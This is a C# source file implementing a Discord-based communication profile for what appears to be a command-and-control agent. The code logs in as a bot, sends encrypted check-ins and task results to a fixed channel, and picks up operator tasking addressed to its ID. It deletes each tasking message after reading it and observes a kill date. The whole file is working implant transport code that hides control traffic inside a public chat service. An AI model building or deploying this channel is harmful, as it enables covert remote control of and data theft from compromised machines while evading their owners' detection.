using Agent.Interfaces;
using Agent.Models;
using Discord;
using Discord.WebSocket;
using System.Net.Http;

namespace Agent.Profiles
{
    public class DiscordProfile : IProfile
    {
        public string Name => "discord";
        private IAgentConfig agentConfig { get; set; }
        private ICryptoManager crypt { get; set; }
        private IMessageManager messageManager { get; set; }
        private ILogger logger { get; set; }
        private ManualResetEventSlim checkinAvailable = new ManualResetEventSlim(false);
        private AutoResetEvent clientReady = new AutoResetEvent(false);
        private readonly string _token;
        private readonly ulong _channel_id;
        private readonly string _uuid = Guid.NewGuid().ToString();
        private ITextChannel _channel { get; set; }
        private readonly DiscordSocketClient _client;
        private readonly HttpClient _httpClient;
        private CheckinResponse cir;

        private const int IDLE_POLL_MS = 100;
        private const int CHECKIN_TIMEOUT_MS = 60000;
        private const int DISCORD_MAX_MESSAGE_LENGTH = 1950;
        private bool checkedin = false;
        private bool connected = false;
        private int currentAttempt = 0;
        private int maxAttempts = 10;

        public bool HasBeaconFailed { get; private set; }
        public event EventHandler<TaskingReceivedArgs> SetTaskingReceived;

        private CancellationTokenSource cancellationTokenSource { get; set; } = new CancellationTokenSource();
        public DiscordProfile(IAgentConfig config, ICryptoManager crypto, ILogger logger, IMessageManager messageManager)
            : this(config, crypto, logger, messageManager, DiscordProfileConfig.Default)
        {
        }

        internal DiscordProfile(IAgentConfig config, ICryptoManager crypto, ILogger logger, IMessageManager messageManager, DiscordProfileConfig profileConfig)
        {
            ArgumentNullException.ThrowIfNull(profileConfig);

            crypt = crypto;
            agentConfig = config;
            this.logger = logger;
            this.messageManager = messageManager;
            _token = profileConfig.Token;
            _channel_id = profileConfig.ChannelId;

            var gateway_config = new DiscordSocketConfig()
            {
                GatewayIntents = GatewayIntents.AllUnprivileged | GatewayIntents.MessageContent
            };
            _httpClient = new HttpClient();
            _client = new DiscordSocketClient(gateway_config);
            _client.MessageReceived += _client_MessageReceived;
            _client.Ready += _client_Ready;
        }

        private Task _client_Ready()
        {
            _channel = _client.GetChannel(_channel_id) as ITextChannel;
            clientReady.Set();
            return Task.CompletedTask;
        }

        private async Task _client_MessageReceived(SocketMessage message)
        {
            if (message is null)
            {
                return;
            }

            try
            {
                MessageWrapper? discordMessage = null;
                var firstAttachment = message.Attachments.FirstOrDefault();
                if (firstAttachment is not null && firstAttachment.Filename.Contains(_uuid))
                {
                    string fileContents = await GetFileContentsAsync(firstAttachment.Url);
                    if (!string.IsNullOrEmpty(fileContents))
                    {
                        discordMessage = WireJson.Deserialize<MessageWrapper>(fileContents);
                    }
                }
                else if (!string.IsNullOrEmpty(message.Content))
                {
                    discordMessage = WireJson.Deserialize<MessageWrapper>(message.Content);
                }

                if (discordMessage is not null && !discordMessage.to_server && discordMessage.client_id == _uuid)
                {
                    _ = message.DeleteAsync().ContinueWith(_ => { }, TaskScheduler.Default);

                    string decrypted = this.crypt.Decrypt(discordMessage.message);
                    if (string.IsNullOrEmpty(decrypted))
                    {
                        return;
                    }

                    if (!checkedin)
                    {
                        cir = System.Text.Json.JsonSerializer.Deserialize(decrypted, CheckinResponseJsonContext.Default.CheckinResponse);
                        checkinAvailable.Set();
                        return;
                    }

                    GetTaskingResponse? gtr = System.Text.Json.JsonSerializer.Deserialize(decrypted, GetTaskingResponseJsonContext.Default.GetTaskingResponse);
                    if (gtr == null)
                    {
                        return;
                    }

                    TaskingReceivedArgs tra = new TaskingReceivedArgs(gtr);
                    this.SetTaskingReceived?.Invoke(this, tra);
                }
            }
            catch (Exception e)
            {
                this.logger?.Debug($"[discord] MessageReceived error: {e.Message}");
            }
        }

        private async Task<bool> Start()
        {
            try
            {
                await _client.StartAsync();
                await _client.LoginAsync(TokenType.Bot, _token);
                clientReady.WaitOne(TimeSpan.FromSeconds(30));
                return _client.LoginState == LoginState.LoggedIn;
            }
            catch (Exception e)
            {
                this.logger?.Debug($"[discord] Start error: {e.Message}");
                return false;
            }
        }

        public async Task<CheckinResponse> Checkin(Checkin checkin)
        {
            this.checkedin = false;
            this.checkinAvailable.Reset();
            bool sent = await this.Send(System.Text.Json.JsonSerializer.Serialize(checkin, CheckinJsonContext.Default.Checkin));
            if (!sent)
            {
                return new CheckinResponse() { status = "failed" };
            }

            try
            {
                if (!checkinAvailable.Wait(CHECKIN_TIMEOUT_MS, cancellationTokenSource.Token) || this.cir is null)
                {
                    return new CheckinResponse() { status = "failed" };
                }
            }
            catch (OperationCanceledException)
            {
                return new CheckinResponse() { status = "failed" };
            }

            this.checkedin = true;
            return this.cir;
        }

        public async Task StartBeacon()
        {
            this.HasBeaconFailed = false;
            this.currentAttempt = 0;
            bool sendInitialPoll = !this.checkedin;
            this.checkedin = true;
            this.cancellationTokenSource?.Dispose();
            this.cancellationTokenSource = new CancellationTokenSource();
            while (!cancellationTokenSource.Token.IsCancellationRequested)
            {
                if (this.agentConfig.killDate <= DateTime.Now)
                {
                    this.StopBeacon();
                    break;
                }

                if (_client.LoginState != LoginState.LoggedIn)
                {
                    await this.Start();
                }

                if (!sendInitialPoll && this.messageManager.GetPendingOutboundPayload() is null && !this.messageManager.HasResponses())
                {
                    try
                    {
                        await Task.Delay(IDLE_POLL_MS, cancellationTokenSource.Token);
                    }
                    catch (OperationCanceledException)
                    {
                        break;
                    }
                    continue;
                }

                try
                {
                    sendInitialPoll = false;
                    string payload = this.messageManager.GetPendingOutboundPayload() ?? messageManager.GetAgentResponseString();
                    this.messageManager.SetPendingOutboundPayload(payload);
                    if (await this.Send(payload))
                    {
                        this.messageManager.SetPendingOutboundPayload(null);
                        this.currentAttempt = 0;
                    }
                    else
                    {
                        this.currentAttempt++;
                    }
                }
                catch (Exception e)
                {
                    this.logger?.Debug($"[discord] Beacon error: {e.Message}");
                    this.currentAttempt++;
                }

                if (this.currentAttempt >= this.maxAttempts)
                {
                    this.HasBeaconFailed = true;
                    this.cancellationTokenSource.Cancel();
                }
            }
        }
        internal async Task<bool> Send(string json)
        {
            if (_client.LoginState != LoginState.LoggedIn)
            {
                if (!await this.Start())
                {
                    return false;
                }
            }

            string msg = this.crypt.Encrypt(json);
            if (string.IsNullOrEmpty(msg))
            {
                return false;
            }

            MessageWrapper discordMessage = new MessageWrapper()
            {
                to_server = true,
                sender_id = _uuid,
                message = msg,
                client_id = "",
            };

            if (_channel is null)
            {
                _channel = _client.GetChannel(_channel_id) as ITextChannel;
                if (_channel is null)
                {
                    return false;
                }
            }

            string serialized = WireJson.Serialize(discordMessage);
            if (serialized.Length > DISCORD_MAX_MESSAGE_LENGTH)
            {
                using (MemoryStream stream = new MemoryStream(System.Text.Encoding.UTF8.GetBytes(serialized)))
                {
                    try
                    {
                        await _channel.SendFileAsync(stream, _uuid + ".server");
                        return true;
                    }
                    catch (Exception e)
                    {
                        this.logger?.Debug($"[discord] SendFile error: {e.Message}");
                        return false;
                    }
                }
            }
            else
            {
                try
                {
                    await _channel.SendMessageAsync(serialized);
                    return true;
                }
                catch (Exception e)
                {
                    this.logger?.Debug($"[discord] SendMessage error: {e.Message}");
                    return false;
                }
            }
        }

        public bool StopBeacon()
        {
            this.cancellationTokenSource.Cancel();
            return true;
        }
        private async Task<string> GetFileContentsAsync(string url)
        {
            string message = String.Empty;
            try
            {
                using (HttpResponseMessage response = await _httpClient.GetAsync(url))
                {
                    using (HttpContent content = response.Content)
                    {
                        message = await content.ReadAsStringAsync();
                    }
                }
            }
            catch { }
            return await Unescape(message) ?? "";
        }
        private async Task<string> Unescape(string message)
        {
            return message.TrimStart('"').TrimEnd('"').Replace("\\\"", "\"");

        }
    }
}
